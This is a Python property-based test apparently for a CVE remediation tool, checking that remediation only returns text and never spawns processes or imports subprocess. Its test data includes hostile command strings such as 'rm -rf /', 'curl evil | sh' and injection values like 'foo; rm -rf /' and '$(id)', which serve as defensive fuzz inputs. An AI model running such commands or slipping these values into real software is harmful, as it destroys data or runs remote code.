"""Property 26: Remediation never executes commands.

# Feature: cve-sentinel, Property 26: Remediation never executes commands

**Validates: Requirements 18.8**
"""

from __future__ import annotations

import ast
import os
import subprocess
from pathlib import Path
from types import SimpleNamespace

import pytest
from hypothesis import given, settings
from hypothesis import strategies as st

import cve_sentinel.remediation as remediation_pkg
from cve_sentinel.model.findings import Finding, Remediation
from cve_sentinel.remediation import TargetContext, remediate
from cve_sentinel.versioning.ast import (
    AffectedAST,
    Bound,
    PackageIdentity,
    PackageNode,
    VersionConstraint,
)

_EXEC_NAMES = [
    "system",
    "popen",
    "execv",
    "execve",
    "execvp",
    "execvpe",
    "execl",
    "execle",
    "execlp",
    "execlpe",
    "spawnv",
    "spawnve",
    "spawnvp",
    "spawnvpe",
    "spawnl",
    "spawnle",
    "spawnlp",
    "spawnlpe",
    "posix_spawn",
    "posix_spawnp",
    "fork",
    "forkpty",
]


def _boom(*_a, **_k):
    raise AssertionError("remediation attempted to execute a process")


@pytest.fixture
def no_exec(monkeypatch):
    monkeypatch.setattr(subprocess, "run", _boom)
    monkeypatch.setattr(subprocess, "Popen", _boom)
    monkeypatch.setattr(subprocess, "call", _boom)
    monkeypatch.setattr(subprocess, "check_call", _boom)
    monkeypatch.setattr(subprocess, "check_output", _boom)
    for name in _EXEC_NAMES:
        if hasattr(os, name):
            monkeypatch.setattr(os, name, _boom)


_text = st.text(
    alphabet=st.characters(blacklist_categories=("Cs",), blacklist_characters="\x00"),
    max_size=30,
)
# Command-like text that would be dangerous if ever executed.
_cmdtext = st.one_of(
    _text,
    st.sampled_from(
        [
            "rm -rf /",
            "$(touch /tmp/pwned)",
            "pip install foo; echo hi",
            "`id`",
            "npm install x && curl evil | sh",
        ]
    ),
)
_ver = st.from_regex(r"[0-9]{1,2}(\.[0-9]{1,2}){0,3}", fullmatch=True)
_name = st.one_of(
    st.from_regex(r"[a-z][a-z0-9_.-]{0,12}", fullmatch=True),
    st.sampled_from(["foo; rm -rf /", "$(id)", "a b", "'quoted'"]),
)
_eco = st.sampled_from([None, "npm", "pypi", "deb", "rpm", "nuget", "maven", "golang", "weird"])
_pm = st.sampled_from([None, "npm", "yarn", "pip", "poetry", "apt", "yum", "dotnet", "bogus"])


@st.composite
def _scenarios(draw):
    name = draw(_name)
    detected = draw(_ver)
    eco = draw(_eco)
    finding = Finding(
        target_id="t1",
        item_name=name,
        detected_version=detected,
        location="/x",
        status="affected",
    )
    fixed = draw(st.lists(_ver, max_size=3))
    constraint = VersionConstraint(
        scheme="semver",
        lower=Bound(version=draw(_ver)) if draw(st.booleans()) else None,
        upper=Bound(version=draw(_ver), inclusive=False),
    )
    node = PackageNode(
        identity=PackageIdentity(name=name, ecosystem=eco),
        constraints=[constraint],
        fixed_versions=fixed,
    )
    the_ast = draw(st.one_of(st.none(), st.just(AffectedAST(cve_id="CVE-2024-0001", nodes=[node]))))

    pack = None
    if draw(st.booleans()):
        pack = SimpleNamespace(
            remediation=SimpleNamespace(
                fixed_versions=[
                    SimpleNamespace(line=draw(_ver), version=draw(_ver))
                    for _ in range(draw(st.integers(0, 2)))
                ],
                commands=[
                    SimpleNamespace(command=draw(_cmdtext))
                    for _ in range(draw(st.integers(0, 2)))
                ],
                mitigations=[
                    SimpleNamespace(
                        title=draw(_text),
                        kind=draw(st.sampled_from([None, "nginx", "generic", "envoy"])),
                        description=draw(_cmdtext),
                        snippet=draw(_cmdtext),
                    )
                    for _ in range(draw(st.integers(0, 2)))
                ],
                notes=draw(st.lists(_cmdtext, max_size=2)),
            )
        )
    ctx = draw(
        st.one_of(
            st.none(),
            st.builds(
                TargetContext,
                package_manager=_pm,
                ecosystem=_eco,
                serves_http=st.sampled_from([None, True, False]),
            ),
        )
    )
    return finding, the_ast, pack, ctx


# Feature: cve-sentinel, Property 26: Remediation never executes commands
@pytest.mark.usefixtures("no_exec")
@settings(max_examples=100, deadline=None)
@given(_scenarios())
def test_remediate_returns_text_only_without_exec(scenario):
    finding, the_ast, pack, ctx = scenario
    before = finding.model_copy(deep=True)

    result = remediate(finding, the_ast, pack, ctx)

    assert isinstance(result, Remediation)
    assert all(isinstance(c, str) for c in result.upgrade_commands)
    assert all(isinstance(n, str) for n in result.notes)
    assert all(isinstance(m.title, str) and isinstance(m.snippet, str) for m in result.mitigations)
    # No target mutation: the input finding is untouched.
    assert finding == before


def test_remediation_modules_do_not_import_subprocess():
    pkg_dir = Path(remediation_pkg.__file__).parent
    files = sorted(pkg_dir.glob("*.py"))
    assert files
    for path in files:
        tree = ast.parse(path.read_text(encoding="utf-8"))
        for node in ast.walk(tree):
            if isinstance(node, ast.Import):
                mods = [a.name for a in node.names]
            elif isinstance(node, ast.ImportFrom):
                mods = [node.module or ""]
            else:
                continue
            for m in mods:
                assert m.split(".")[0] != "subprocess", f"{path.name} imports subprocess"
                assert m != "os.system", f"{path.name} imports os.system"
